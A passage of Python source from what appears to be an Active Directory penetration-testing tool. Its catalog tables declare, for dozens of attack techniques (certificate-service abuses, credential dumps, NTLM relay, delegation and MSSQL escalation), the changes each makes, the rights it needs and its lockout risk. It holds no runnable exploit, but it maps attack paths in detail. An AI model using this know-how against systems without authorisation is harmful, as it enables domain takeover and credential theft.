    "readlapspassword": (),
    # ── ADCS. Every abuse ADscan executes converges on ONE disclosure point,
    # ``adcs/esc_cleanup.py::register_issued_certificate`` (native enrollment via
    # ``adcs/cert_request.py``, the relay ESCs via ``adcs/esc_relay.py``).
    "adcsesc1": ("issued_certificate",),
    "adcsesc2": ("issued_certificate",),
    "adcsesc3": ("issued_certificate",),
    "adcsesc6": ("issued_certificate",),
    # ESC7 grants itself the CA officer right and publishes the SubCA template
    # for the request, removing both afterwards (``adcs/esc_ca_manage.py``).
    "adcsesc7": ("ca_officer_added", "ca_template_enabled", "issued_certificate"),
    # The Kerberos-relay variant (chosen when the target has NTLM disabled) also
    # writes a short-lived ADIDNS A record (the DNS-prefix alias). The NTLM
    # variant writes no DNS record; the declaration is the honest superset of
    # what ESC8 CAN change. Both are registered + settled through the ledger.
    "adcsesc8": ("issued_certificate", "dns_record_added"),
    # ESC9 adds a shadow credential to the controlled account and swaps its UPN
    # to the target's for the request, restoring both afterwards
    # (``adcs/esc_principal_write.py::run_esc9``).
    "adcsesc9": ("shadow_credentials_added", "upn_changed", "issued_certificate"),
    "adcsesc11": ("issued_certificate",),
    "adcsesc13": ("issued_certificate",),
    # ESC14 creates a machine account it controls; variant A writes the target's
    # altSecurityIdentities, variants B/C/D write a mapping attribute on that
    # machine account. All are removed afterwards
    # (``adcs/esc_principal_write.py::run_esc14``).
    "adcsesc14": (
        "computer_account_created",
        "altsecurityidentities_written",
        "victim_attribute_written",
        "issued_certificate",
    ),
    # ESC15 method A grants replication rights on the domain object over the
    # certificate bind, recorded as an ACE the cleanup service removes and
    # verifies at exit (``adcs/esc_enrollment.py``).
    "adcsesc15": ("dacl_ace_added", "issued_certificate"),
    "coerceandrelayntlmtoadcs": ("issued_certificate",),
    # ESC4 rewrites the template before requesting the certificate.
    "adcsesc4": ("template_mutated", "issued_certificate"),
    # ESC5 steals the CA signing key and forges offline, leaving a transient
    # service and key file on the CA host while it does.
    "adcsesc5": (
        "ca_private_key_exfiltrated",
        "ca_backup_service",
        "ca_backup_temp_pfx",
        "forged_certificate",
    ),
    # ── NTLM relay to RBCD / shadow credentials.
    "ntlmv1relayrbcd": ("machine_account_created", "rbcd_delegation_added"),
    "ntlmv1relayshadowcreds": ("keycredentiallink_added",),
    # ── SPN relocation.
    "spnjack": ("spn_relocated",),
    # ── Native credential dumps: the artefacts land on the HOST filesystem.
    "dumplsass": ("file_written", "file_uploaded"),
    "dumplsa": ("file_written",),
    # DumpSAM prefers an inline registry read (no disk artefact); the fallback
    # route exports the SAM + SYSTEM hives to the host and removes them, so the
    # ledger declares the write it MAY make rather than the quieter route.
    "dumpsam": ("file_written",),
    "dumpdpapi": ("file_written",),
    "backupoperatorescalation": ("file_written",),
    # Broadcast name-resolution poisoning answers LLMNR / NBT-NS / mDNS queries on
    # the segment and keeps the captured responses in the operator's workspace.
    # It writes nothing to an assessed host or to the directory (cli/poisoning.py
    # registers no change). Its presence on the client network is a SERVICE
    # interference (``_SERVICE_INTERFERENCE_DECLARATIONS`` = transient), which is
    # what keeps it out of Production-sensitive, not an environment change.
    "poisoncapturentlmv2crack": (),
    # ── Entry vectors. Every branch of ``cli/spraying.py`` authenticates and
    # writes nothing to the directory (the combo files it builds are local to
    # the operator). GPP and user-description harvesting are SMB/LDAP READS
    # whose recovered secrets are verified by authenticating.
    "blankpassword": (),
    "computerpre2k": (),
    "passwordspray": (),
    "useraspass": (),
    "gpppassword": (),
    "userdescription": (),
    # A credential found in a share file or a host file is a READ; inside a route
    # the step reuses the held credential or verifies the stored one by signing
    # in. Nothing is written to the directory or to a host.
    "passwordinshare": (),
    "passwordinfile": (),
    # ── Kerberos. Roasting reads: ``kerberoast`` filters on accounts that
    # ALREADY hold an SPN and never adds or moves one; AS-REP roasting requests
    # a ticket; the key-list service parses a KERB-KEY-LIST-REQ reply. The RODC
    # golden ticket is forged in memory and written to the operator's own
    # workspace, never to the client.
    "kerberoasting": (),
    "asreproasting": (),
    "kerberoskeylist": (),
    "forgerodcgoldenticket": (),
    "timeroasting": (),
    # ── Read-only credential-access relations.
    "hasshadowcredentials": (),
    "readshare": (),
    # ── Trust. ``raisechild`` replicates and forges locally; the poisoned TGT
    # never becomes a directory object.
    "raisechild": (),
    # Cross-forest TGT delegation adds a relay SPN to the trusted DC's machine
    # account and an ADIDNS A record, both inside an RAII scope that removes
    # them on exit.
    "crossorgtgtdelegation": ("spn_added", "dns_record_added"),
    # ── RODC. Staging an extractor binary on the RODC host is a file upload,
    # disclosed and settled through the remote-artefact seam
    # (``remote_artifact_disclosure``) like every other host file.
    "extractrodckrbtgtsecret": ("file_uploaded",),
    # Adding the target to the RODC password-replication policy is an LDAP
    # modify of msDS-RevealOnDemandGroup (and, when present, a temporary
    # emptying of msDS-NeverRevealGroup) on the RODC computer object.
    "preparerodccredentialcaching": ("rodc_prp_modified",),
    # ── Reads confirmed against the executor.
    # OPENROWSET bulk read is a pure SELECT ... FROM OPENROWSET(BULK ...): no
    # temp table, no BULK INSERT, no sp_configure.
    "mssql_openrowset_bulk_read": (),
    # ── No executor: nothing in attack_path_execution or the follow-ups
    # dispatches these, so the catalog marks them ``unsupported`` (detected and
    # mapped, never run) and they write nothing because they do not run.
    # tests/unit/services/test_catalog_support_kind_matches_executor.py keeps
    # that declaration honest in both directions.
    "mssql_impersonate_login": (),
    "mssql_trustworthy_db_escalation": (),
    # MSSQL NetNTLMv2 theft has no executor branch either: nothing in the
    # attack-path executor or the MSSQL services dispatches this relation, and
    # the only xp_dirtree code ADscan runs is the read-only credential-hygiene
    # review (mssql_xp_dirtree_review_service), which walks directories and
    # never coerces authentication. So it writes nothing because it does not
    # run, which the matrix states as such rather than as "audited read-only".
    "mssql_ntlmv2_theft": (),
    # HasSession is the CONTEXTUAL step: it proves the session exists and that
    # the executing actor administers the host (a read-only access check), and it
    # writes nothing. The follow-ups it unlocks do the writing, each under its
    # own relation so the report attributes every change to the step that made it.
    "hassession": (),
    # ScheduledTask runs commands as the logged-on user through a Task Scheduler
    # task: it registers a task and an ADMIN$ log file. Only when the session
    # user already administers the domain (decided live from its group SIDs,
    # before any write) it creates a domain account and adds it to Domain Admins;
    # any other session runs one read-only ``whoami`` and writes no account or
    # membership. The two conditional kinds stay declared (the catalog has no
    # conditional field); the rollback line states the condition
    # (check_registry_builder.ROLLBACK_DETAIL_OVERRIDES). Every one of those writes is
    # registered with the change ledger at the write site (the account and the
    # membership in cli/attack_path_execution.py, the task and the file through
    # ``remote_artifact_disclosure``), and the rollback settles each record only
    # after a confirming re-read (``run_revert_with_precedence``), or leaves it
    # ``manual_required``. Locked by
    # tests/unit/services/test_attack_path_writes_route_through_ledger.py.
    "scheduledtask": (
        "scheduled_task_created",
        "file_written",
        "user_created",
        "group_membership_added",
    ),
    # GPOImmediateTask plants an item-targeted Immediate Scheduled Task on the
    # writable GPO (a SYSVOL directory + file, the gpt.ini version bump and the
    # GPO's LDAP versionNumber bump), and its payload creates a local
    # administrator on the one targeted computer at that computer's next policy
    # refresh. The four GPO artefacts at the plant site are ledgered
    # (gpo_immediate_task_service); the scheduled task, the account and its local
    # Administrators membership are the task's effects on the target at its next
    # gpupdate (4698 then 4720/4732), confirmed and then reverted through the
    # cleanup account. The cleanup account reverts each
    # after a confirming re-read, or leaves it manual_required. The plant is
    # ledgered before the bounded wait, so a crash between plant and revert
    # still leaves an entry the final revert pass can undo.
    "gpoimmediatetask": (
        "gpo_sysvol_dir_created",
        "gpo_sysvol_file_created",
        "gpo_gpt_ini_modified",
        "gpo_ldap_attribute_modified",
        "scheduled_task_created",
        "user_created",
        "group_membership_added",
    ),
    # WriteLogonScript stages a .bat on NETLOGON/SYSVOL and overwrites the
    # target user's scriptPath; the script resets another user's password when
    # that user next logs on.
    "writelogonscript": (
        "file_uploaded",
        "logon_script_path_modified",
        "password_changed",
    ),
    # ── Lateral movement and delegation.
    # The ACCESS VERIFICATION of every one of these is read-only (an SMB
    # tree_connect, a WinRM probe script, an RDP handshake, a SELECT). What can
    # write is the post-success follow-up the operator chooses on a terminal
    # step, and that is attributed here because the client sees it as part of
    # the technique.
    #
    # AdminTo: the post-success credential harvest runs a registry/LSASS dump,
    # whose fallback saves a hive and whose LSASS backends push a helper binary.
    "adminto": ("file_written", "file_uploaded"),
    # CanPSRemote: the WinRM follow-up uploads the pivot agent and stages a zip
    # under the target's temp directory, both disclosed to the change ledger at
    # the write site (services/pivot_service.py).
    "canpsremote": ("file_uploaded", "file_written"),
    # CanRDP: no ledger write; the follow-up launches a LOCAL client. The check
    # itself is a full Remote Desktop sign-in, which makes Windows create the
    # account's user profile on the host: that residue is declared on the check
    # (check_registry_builder.HOST_SIGN_IN_RESIDUE), not as a ledger kind.
    "canrdp": (),
    # SQLAccess / SQLAdmin: verification is read-only; the post-auth workflow
    # flips xp_cmdshell and the takeover creates a database/host admin account.
    "sqlaccess": ("mssql_xp_cmdshell_enabled", "mssql_postex_account"),
    "sqladmin": ("mssql_xp_cmdshell_enabled", "mssql_postex_account"),
    # FullControlShare / WriteShare / GuestSession: no executor branch, so
    # ``unsupported`` in the catalog. Share writability is derived from
    # maximal-access, never from a test write.
    "fullcontrolshare": (),
    "writeshare": (),
    "guestsession": (),
    # AllowedToDelegate: S4U2Self + S4U2Proxy; the ccache lands in the
    # operator's workspace. No LDAP modify. The Kerberos-only variant (no
    # protocol transition) writes the directory and is its own check,
    # ``module:kerberos_only_constrained_delegation`` (scan_phases), so this
    # read-only declaration stays true and the step keeps its placement.
    "allowedtodelegate": (),
    # AllowedToAct is the INBOUND RBCD consumer: it exploits an attribute the
    # client already set and mints a ticket. It does NOT create a machine
    # account and never writes msDS-AllowedToActOnBehalfOfOtherIdentity. The
    # membership that enables it comes from a separate AddMember step, which is
    # where that write belongs.
    "allowedtoact": (),
    # ── MSSQL command channel and SYSTEM escalation.
    "xp_cmdshell": ("mssql_xp_cmdshell_enabled",),
    # The SeImpersonate session's setup flips the instance CLR settings it needs
    # (registered as ``mssql_clr_config_changed``) and the admin-user step mints
    # an administrator account (``mssql_admin_account_created``); both are
    # settled with a confirming re-read at teardown.
    "mssql_seimpersonate_escalation": (
        "mssql_clr_assembly_loaded",
        "mssql_clr_config_changed",
        "mssql_postex_account",
        "mssql_admin_account_created",
        # Promoting an account the session already controls (no account is
        # minted) adds it to Domain Admins or the local Administrators group.
        "group_membership_added",
    ),
    "mssql_token_theft_escalation": ("mssql_clr_assembly_loaded",),
}

# A technique ADscan does NOT execute writes nothing by construction: the
# coverage matrix reports it as detected and mapped. Declaring this from
# ``support_kind`` keeps the ~30 non-executable entries out of the hand-
# maintained map while still leaving a NEW *supported* technique undeclared.
for _rel, _entry_obj in ATTACK_STEP_CATALOG.items():
    if _rel in _ENVIRONMENT_CHANGE_DECLARATIONS:
        continue
    if _entry_obj.support_kind in {"unsupported", "policy_blocked", "context"}:
        _ENVIRONMENT_CHANGE_DECLARATIONS[_rel] = ()

ATTACK_STEP_CATALOG = {  # type: ignore[assignment]
    _rel: (
        replace(
            _entry_obj, environment_change_kinds=_ENVIRONMENT_CHANGE_DECLARATIONS[_rel]
        )
        if _rel in _ENVIRONMENT_CHANGE_DECLARATIONS
        else _entry_obj
    )
    for _rel, _entry_obj in ATTACK_STEP_CATALOG.items()
}


# ── Access on the target each step needs ─────────────────────────────────────
#: Sentinel values of ``AttackStepCatalogEntry.required_target_right``.
REQUIRED_RIGHT_OWNER = "owner"
#: Explicit "no right on a target": the source context alone says who can run
#: it. Declared rather than left unset so a step can never fall back to "any
#: authenticated account" by omission (tests/unit/services/test_required_target_rights.py).
REQUIRED_RIGHT_NONE_ON_TARGET = "none_on_target"
REQUIRED_RIGHT_HOST_LOCAL_ADMIN = "host_local_admin"
REQUIRED_RIGHT_HOST_WINRM = "host_winrm"
REQUIRED_RIGHT_HOST_RDP = "host_rdp"
REQUIRED_RIGHT_BACKUP_OPERATORS = "backup_operators"
REQUIRED_RIGHT_RODC_HOST_ADMIN = "rodc_host_admin"
REQUIRED_RIGHT_RODC_KRBTGT_KEY = "rodc_krbtgt_key"
REQUIRED_RIGHT_SPN_JACKING = "spn_jacking"
REQUIRED_RIGHT_CONSTRAINED_DELEGATION = "constrained_delegation"
REQUIRED_RIGHT_RBCD_TRUSTEE = "rbcd_trustee"
REQUIRED_RIGHT_CHILD_DOMAIN_COMPROMISED = "child_domain_compromised"
REQUIRED_RIGHT_TRUSTED_FOREST_COMPROMISED = "trusted_forest_compromised"
REQUIRED_RIGHT_KEY_CREDENTIAL_PRIVATE_KEY = "key_credential_private_key"
REQUIRED_RIGHT_SQL_LOGIN = "sql_login"
REQUIRED_RIGHT_SQL_SYSADMIN = "sql_sysadmin"
REQUIRED_RIGHT_WRITABLE_GPO = "writable_gpo"
#: Every sentinel value (never a directory right name); safeguard_profile words each.
REQUIRED_RIGHT_SENTINELS: frozenset[str] = frozenset(
    {
        "owner",
        "ca_host_admin",
        "none_on_target",
        "host_local_admin",
        "host_winrm",
        "host_rdp",
        "backup_operators",
        "rodc_host_admin",
        "rodc_krbtgt_key",
        "spn_jacking",
        "constrained_delegation",
        "rbcd_trustee",
        "child_domain_compromised",
        "trusted_forest_compromised",
        "key_credential_private_key",
        "sql_login",
        "sql_sysadmin",
        "dnsadmins",
        "print_operators",
        "privileged_group_member",
        "recovered_domain_password",
        "recovered_local_password",
        "unauthenticated_network",
        "authenticated_any",
        "unconstrained_delegation_host",
        "sql_impersonate",
        "sql_trustworthy_db_owner",
        "guest_enabled",
        "host_dcom",
        "share_write",
        "share_read",
        "share_full_control",
        "captured_netntlmv1",
        "writable_gpo",
    }
)
REQUIRED_RIGHT_CA_HOST_ADMIN = "ca_host_admin"

# Right names are the directory's own (as BloodHound prints the edge), so they
# read the same in every language the matrix renders.
_REQUIRED_TARGET_RIGHTS: dict[str, str] = {
    "genericall": "GenericAll",
    "genericwrite": "GenericWrite",
    "owns": REQUIRED_RIGHT_OWNER,
    "forcechangepassword": "ForceChangePassword",
    "addself": "AddSelf",
    "addmember": "AddMember",
    "readgmsapassword": "ReadGMSAPassword",
    "readlapspassword": "ReadLAPSPassword",
    "synclapspassword": "SyncLAPSPassword",
    "writedacl": "WriteDacl",
    "writeowner": "WriteOwner",
    "writeaccountrestrictions": "WriteAccountRestrictions",
    "writespn": "WriteSPN",
    "writelogonscript": "WriteProperty (scriptPath)",
    "addkeycredentiallink": "AddKeyCredentialLink",
    "allextendedrights": "AllExtendedRights",
    "dcsync": "DS-Replication-Get-Changes + DS-Replication-Get-Changes-All",
    "getchanges": "DS-Replication-Get-Changes",
    "getchangesall": "DS-Replication-Get-Changes-All",
    "getchangesinfilteredset": "DS-Replication-Get-Changes-In-Filtered-Set",
    # ESC4 rewrites the certificate template: any write right on its object.
    "adcsesc4": "GenericAll / GenericWrite / WriteDacl / WriteOwner / WriteProperty",
    # ESC9 writes shadow credentials and the UPN of the target account
    # (services/adcs/esc_principal_write.py::run_esc9).
    "adcsesc9": "GenericWrite",
    # ESC7 drives the CA through ICertAdminD with the ManageCA right
    # (services/adcs/ca_admin.py).
    "adcsesc7": "ManageCA",
    # ESC5 backs up the CA key through a service on the CA host
    # (services/adcs/ca_backup.py): local administrator there.
    "adcsesc5": REQUIRED_RIGHT_CA_HOST_ADMIN,
    # ESC12 reads the YubiHSM password from the CA host registry, which only an
    # administrator of that host can do remotely.
    "adcsesc12": REQUIRED_RIGHT_CA_HOST_ADMIN,
    # Enrollment ESCs: the enroller needs the Enroll right on the vulnerable
    # template (services/adcs/cert_request.py requests as the source account).
    "adcsesc1": "Enroll",
    "adcsesc2": "Enroll",
    "adcsesc3": "Enroll",
    "adcsesc6": "Enroll",
    "adcsesc13": "Enroll",
    "adcsesc14": "Enroll",
    "adcsesc15": "Enroll",
    # Relay to the CA's enrollment endpoint: the relayed victim enrolls, the
    # source only needs an account that can trigger the coercion.
    "adcsesc8": REQUIRED_RIGHT_NONE_ON_TARGET,
    "adcsesc11": REQUIRED_RIGHT_NONE_ON_TARGET,
    "coerceandrelayntlmtoadcs": REQUIRED_RIGHT_NONE_ON_TARGET,
    # NTLMv1 relays: the relayed victim performs the write; the source only
    # coerces it (and, for RBCD, creates a computer under the machine quota).
    "ntlmv1relayrbcd": REQUIRED_RIGHT_NONE_ON_TARGET,
    "ntlmv1relayshadowcreds": REQUIRED_RIGHT_NONE_ON_TARGET,
    # Host access edges: each executor connects to the host with a protocol
    # that only an account in the matching local group can use.
    "adminto": REQUIRED_RIGHT_HOST_LOCAL_ADMIN,
    "hassession": REQUIRED_RIGHT_HOST_LOCAL_ADMIN,
    "scheduledtask": REQUIRED_RIGHT_HOST_LOCAL_ADMIN,
    # GPOImmediateTask reaches the computer through a GPO that applies to it: the
    # right is write access on that GPO, not any right on the computer.
    "gpoimmediatetask": REQUIRED_RIGHT_WRITABLE_GPO,
    "canpsremote": REQUIRED_RIGHT_HOST_WINRM,
    "canrdp": REQUIRED_RIGHT_HOST_RDP,
    "dumplsa": REQUIRED_RIGHT_HOST_LOCAL_ADMIN,
    "dumplsass": REQUIRED_RIGHT_HOST_LOCAL_ADMIN,
    "dumpsam": REQUIRED_RIGHT_HOST_LOCAL_ADMIN,
    "dumpdpapi": REQUIRED_RIGHT_HOST_LOCAL_ADMIN,
    # Backup Operators: SeBackupPrivilege on the domain controller, which is
    # what lets the executor read the registry hives there.
    "backupoperatorescalation": REQUIRED_RIGHT_BACKUP_OPERATORS,
    # RODC chain: the RODC policy write needs WriteProperty on the attribute,
    # the extraction needs administrator on the RODC, and the two Kerberos
    # techniques consume the RODC krbtgt key the extraction produced.
    "preparerodccredentialcaching": "WriteProperty (msDS-RevealOnDemandGroup)",
    "extractrodckrbtgtsecret": REQUIRED_RIGHT_RODC_HOST_ADMIN,
    "forgerodcgoldenticket": REQUIRED_RIGHT_RODC_KRBTGT_KEY,
    "kerberoskeylist": REQUIRED_RIGHT_RODC_KRBTGT_KEY,
    # SPN-jacking relocates the delegated SPN (WriteSPN on its current holder
    # and on the target computer) and then uses the source's constrained
    # delegation with protocol transition (services/exploitation/spnjack_executor.py).
    "spnjack": REQUIRED_RIGHT_SPN_JACKING,
    # Delegation consumers: the right is a configuration ON the source account
    # or ON the target attribute, not an ACE the source holds.
    "allowedtodelegate": REQUIRED_RIGHT_CONSTRAINED_DELEGATION,
    "allowedtoact": REQUIRED_RIGHT_RBCD_TRUSTEE,
    # Trust escalations consume material from a domain already compromised.
    "raisechild": REQUIRED_RIGHT_CHILD_DOMAIN_COMPROMISED,
    "crossorgtgtdelegation": REQUIRED_RIGHT_TRUSTED_FOREST_COMPROMISED,
    # A key credential already present on the object: PKINIT needs its private key.
    "hasshadowcredentials": REQUIRED_RIGHT_KEY_CREDENTIAL_PRIVATE_KEY,
    # Share read: the share must grant read access to the source.
    "readshare": "Read",
    # SQL Server: a login on the instance; sysadmin for command execution.
    "sqlaccess": REQUIRED_RIGHT_SQL_LOGIN,
    "sqladmin": REQUIRED_RIGHT_SQL_SYSADMIN,
    "xp_cmdshell": REQUIRED_RIGHT_SQL_SYSADMIN,
    "mssql_openrowset_bulk_read": REQUIRED_RIGHT_SQL_SYSADMIN,
    # Steps that start from a session the source context already names (an
    # MSSQL command channel), and every credential-access technique that any
    # authenticated (or unauthenticated) account can run: no right on a target.
    "mssql_seimpersonate_escalation": REQUIRED_RIGHT_NONE_ON_TARGET,
    "mssql_token_theft_escalation": REQUIRED_RIGHT_NONE_ON_TARGET,
    "kerberoasting": REQUIRED_RIGHT_NONE_ON_TARGET,
    "asreproasting": REQUIRED_RIGHT_NONE_ON_TARGET,
    "timeroasting": REQUIRED_RIGHT_NONE_ON_TARGET,
    "passwordspray": REQUIRED_RIGHT_NONE_ON_TARGET,
    "blankpassword": REQUIRED_RIGHT_NONE_ON_TARGET,
    "useraspass": REQUIRED_RIGHT_NONE_ON_TARGET,
    "computerpre2k": REQUIRED_RIGHT_NONE_ON_TARGET,
    "gpppassword": REQUIRED_RIGHT_NONE_ON_TARGET,
    "userdescription": REQUIRED_RIGHT_NONE_ON_TARGET,
    "poisoncapturentlmv2crack": REQUIRED_RIGHT_NONE_ON_TARGET,
    # Techniques ADscan detects but does not run (and observed pivots): the
    # access an attacker needs to carry them out, so the matrix never falls
    # back to "any authenticated account" by omission. ESC17 and NTLMv1 enabled
    # stay undeclared and print "Not stated".
    "privilegedgroupcontrol": "privileged_group_member",
    "printoperatorabuse": "print_operators",
    "dnsadminabuse": "dnsadmins",
    "localadminpassreuse": "recovered_local_password",
    "localcredtodomainreuse": "recovered_local_password",
    "domainpassreuse": "recovered_domain_password",
    "zerologon": "unauthenticated_network",
    "ms17-010": "unauthenticated_network",
    "nopac": REQUIRED_RIGHT_NONE_ON_TARGET,
    "printnightmare": REQUIRED_RIGHT_NONE_ON_TARGET,
    "certighost": REQUIRED_RIGHT_NONE_ON_TARGET,
    "ldapanonymousbind": REQUIRED_RIGHT_NONE_ON_TARGET,
    "mseven": "authenticated_any",
    "dfscoerce": "authenticated_any",
    "petitpotam": "authenticated_any",
    "printerbug": "authenticated_any",
    "unconstraineddelegation": "unconstrained_delegation_host",
    "mssql_linked_server_lateral": "sql_login",
    "mssql_ntlmv2_theft": "sql_login",
    "mssql_impersonate_login": "sql_impersonate",
    "mssql_trustworthy_db_escalation": "sql_trustworthy_db_owner",
    "guestsession": "guest_enabled",
    "executedcom": "host_dcom",
    "adcsesc10": "GenericWrite",
    "adcsesc16": "GenericWrite",
    "managerodcprp": "WriteProperty (msDS-RevealOnDemandGroup, msDS-NeverRevealGroup)",
    "writesmbpath": "share_write",
    "writeshare": "share_write",
    "passwordinshare": "share_read",
    "passwordinfile": "share_read",
    "fullcontrolshare": "share_full_control",
    "crackntlmv1": "captured_netntlmv1",
}

ATTACK_STEP_CATALOG = {  # type: ignore[assignment]
    _rel: (
        replace(_entry_obj, required_target_right=_REQUIRED_TARGET_RIGHTS[_rel])
        if _rel in _REQUIRED_TARGET_RIGHTS
        else _entry_obj
    )
    for _rel, _entry_obj in ATTACK_STEP_CATALOG.items()
}


# ── Scan-policy declarations ─────────────────────────────────────────────────
# Family of every non-context relation (closed taxonomy:
# ``adscan_core.scan_policy.families``). A finding and the technique that
# exploits it share a family, so "turn off Kerberoasting" finds both rows in one
# place. Unsupported relations carry a family too: they are not checks today,
# but the day one becomes executable it lands in the right place with no edit.
#: AD CS relations are read from their SSOT (``adscan_core.adcs_relations``),
#: never re-listed here (tests/unit/core/test_adcs_relations.py).
_ADCS_CATALOG_RELATIONS: frozenset[str] = frozenset(
    _rel for _rel in ATTACK_STEP_CATALOG if is_adcs_relation(_rel)
)
_FAMILY_DECLARATIONS: dict[str, str] = {
    **{_rel: "adcs" for _rel in _ADCS_CATALOG_RELATIONS},
    **{
    _rel: _fam
    for _fam, _rels in (
        (
            "acl_abuse",
            (
                "addkeycredentiallink", "addmember", "addself", "allextendedrights",
                "genericall", "genericwrite", "owns",
                "writeaccountrestrictions", "writedacl", "writelogonscript",
                "writeowner", "writespn",
            ),
        ),
        ("password_changes", ("forcechangepassword",)),
        (
            "credential_dumping",
            (
                "readgmsapassword", "readlapspassword", "synclapspassword", "dcsync",
                "dumpdpapi", "dumplsa", "dumplsass", "dumpsam",
                "extractrodckrbtgtsecret", "forgerodcgoldenticket", "kerberoskeylist",
                "hasshadowcredentials", "getchanges", "getchangesall",
                "getchangesinfilteredset",
            ),
        ),
        (
            "lateral_movement",
            (
                "adminto", "canpsremote", "canrdp", "executedcom", "gpoimmediatetask",
                "hassession", "scheduledtask",
            ),
        ),
        ("unauthenticated", ("guestsession", "ldapanonymousbind")),
        (
            "credentials_exposed",
            ("readshare", "gpppassword", "userdescription", "passwordinfile", "passwordinshare"),
        ),
        (
            "coercion_relay",
            (
                "writeshare", "fullcontrolshare", "crackntlmv1", "ntlmv1relayrbcd",
                "ntlmv1relayshadowcreds", "poisoncapturentlmv2crack", "dfscoerce",
                "petitpotam", "printerbug", "mseven",
            ),
        ),
        (
            "delegation_trusts",
            (
                "allowedtoact", "allowedtodelegate", "unconstraineddelegation",
                "spnjack", "crossorgtgtdelegation", "raisechild",
            ),
        ),
        ("kerberos_roasting", ("asreproasting", "kerberoasting", "timeroasting")),
        (
            "privileged_groups",
            (
                "backupoperatorescalation", "dnsadminabuse", "printoperatorabuse",
                "privilegedgroupcontrol", "preparerodccredentialcaching",
            ),
        ),
        ("password_attacks", ("blankpassword", "computerpre2k", "passwordspray", "useraspass")),
        ("cve", ("ms17-010", "nopac", "printnightmare", "zerologon")),
        (
            "mssql",
            (
                "mssql_impersonate_login", "mssql_ntlmv2_theft",
                "mssql_openrowset_bulk_read", "mssql_seimpersonate_escalation",
                "mssql_token_theft_escalation", "mssql_trustworthy_db_escalation",
                "sqlaccess", "sqladmin", "xp_cmdshell",
            ),
        ),
    )
    for _rel in _rels
    },
}

#: Executable AD CS relations: each authenticates with a verified credential or
#: a relayed machine authentication, so none sends an unverified password.
_EXECUTABLE_ADCS_RELATIONS: frozenset[str] = frozenset(
    _rel
    for _rel in _ADCS_CATALOG_RELATIONS
    if ATTACK_STEP_CATALOG[_rel].support_kind in {"supported", "policy_blocked"}
)
#: AD CS relations that relay a coerced authentication (``transient``).
_RELAYING_ADCS_RELATIONS: frozenset[str] = frozenset(
    {"adcsesc8", "adcsesc11", "coerceandrelayntlmtoadcs"}
)

# Lockout risk of every EXECUTABLE relation (``supported`` + ``policy_blocked``),
# as ``(lockout_risk, lockout_guard)``. AUTHORING RULE: declare a value only after
# reading what the execution path sends.
#   * ``bounded`` / ``spray_eligibility``: the user-account spray executors run
#     ``compute_spraying_eligibility`` + ``_enforce_lockout_guardrail``
#     (``cli/spraying.py::execute_password_spray_attack_step``).
#   * ``bounded`` / ``single_attempt_per_candidate``: a password DISCOVERED in a
#     description, GPP file or share is validated once through ``add_credential``;
#     a rejected secret is demoted, never retried against that account
#     (``cli/creds.py`` rejected-credential handling).
#   * ``none`` for the roasts only: a TGS-REQ with a valid TGT, an AS-REQ without
#     pre-authentication and an unauthenticated NTP request send no password, so
#     no account's failed sign-in count can move.
#   * ``bounded`` / ``one_guess_per_computer_account`` for pre2k. Computer
#     accounts do not lock out, but each wrong guess still raises the account's
#     badPwdCount and writes its badPasswordTime on the DC (measured on GOAD at
#     the 14.0.0 release gate): it sends a password attempt, so it is never
#     ``none``, and Production-sensitive (no password attempts) leaves it off.
#     ``lockout_risk`` is the axis that says whether a check sends password
#     attempts at all (its ``none`` / ``not_applicable`` labels both promise it
#     does not), so this is the truthful value, not a new axis.
#   * ``not_applicable``: the step authenticates only with a credential already
#     verified, or not at all (reads, relays, coerced machine authentication).
_LOCKOUT_DECLARATIONS: dict[str, tuple[str, str]] = {
    "passwordspray": ("bounded", "spray_eligibility"),
    "useraspass": ("bounded", "spray_eligibility"),
    "blankpassword": ("bounded", "spray_eligibility"),
    "userdescription": ("bounded", "single_attempt_per_candidate"),
    "gpppassword": ("bounded", "single_attempt_per_candidate"),
    # Same as the two above: at most one sign-in to verify the stored credential.
    "passwordinshare": ("bounded", "single_attempt_per_candidate"),
    "passwordinfile": ("bounded", "single_attempt_per_candidate"),
    "readshare": ("bounded", "single_attempt_per_candidate"),
    "kerberoasting": ("none", ""),
    "asreproasting": ("none", ""),
    "timeroasting": ("none", ""),
    "computerpre2k": ("bounded", "one_guess_per_computer_account"),
    #   * ``bounded`` / ``live_lockout_headroom``: the DPAPI dump verifies every
    #     domain password it recovers by requesting a ticket as that account
    #     (``dpapi_credential_processor.process_dpapi_credentials``): at most two
    #     candidates per account, each allowed by the auth attempt guard, which
    #     reads the account's live badPwdCount and threshold in a real
    #     environment and never re-sends a rejected secret.
    "dumpdpapi": ("bounded", "live_lockout_headroom"),
    **{_rel: ("not_applicable", "") for _rel in _EXECUTABLE_ADCS_RELATIONS},
    **{
        _rel: ("not_applicable", "")
        for _rel in (
            "addkeycredentiallink", "addmember", "addself",
            "adminto", "allextendedrights", "allowedtoact", "allowedtodelegate",
            "backupoperatorescalation", "canpsremote", "canrdp",
            "crossorgtgtdelegation", "dcsync",
            "dnsadminabuse", "dumplsa", "dumplsass", "dumpsam",
            "extractrodckrbtgtsecret", "forcechangepassword",
            "forgerodcgoldenticket", "fullcontrolshare", "genericall",
            "genericwrite", "gpoimmediatetask", "guestsession", "hassession",
            "hasshadowcredentials",
            "kerberoskeylist", "mssql_impersonate_login", "mssql_ntlmv2_theft",
            "mssql_openrowset_bulk_read", "mssql_seimpersonate_escalation",
            "mssql_token_theft_escalation", "mssql_trustworthy_db_escalation",
            "nopac", "ntlmv1relayrbcd", "ntlmv1relayshadowcreds", "owns",
            "poisoncapturentlmv2crack", "preparerodccredentialcaching",
            "printnightmare", "raisechild", "readgmsapassword", "readlapspassword",
            "scheduledtask", "spnjack", "sqlaccess", "sqladmin",
            "writeaccountrestrictions", "writedacl", "writelogonscript",
            "writeowner", "writeshare", "writespn", "xp_cmdshell", "zerologon",
        )
    },
}

# Service interference of every EXECUTABLE relation. ``transient``: while it runs
# the step makes a server authenticate to the scanner (coercion), relays that
# authentication, or answers other machines' traffic. Nothing is written, no
# account can lock, but an operations team would not call it invisible.
_SERVICE_INTERFERENCE_DECLARATIONS: dict[str, str] = {
    **{
        _rel: ("transient" if _rel in _RELAYING_ADCS_RELATIONS else "none")
        for _rel in _EXECUTABLE_ADCS_RELATIONS
    },
    "poisoncapturentlmv2crack": "transient",
    "ntlmv1relayrbcd": "transient",
    "ntlmv1relayshadowcreds": "transient",
    "mssql_ntlmv2_theft": "transient",
    # GPOImmediateTask can FORCE the target's Group Policy refresh (the Invoke-GPUpdate
    # equivalent) when the policy's ``force_gpo_refresh`` setting allows it, and a
    # forced ``gpupdate /force`` applies ALL pending Group Policy on that computer,
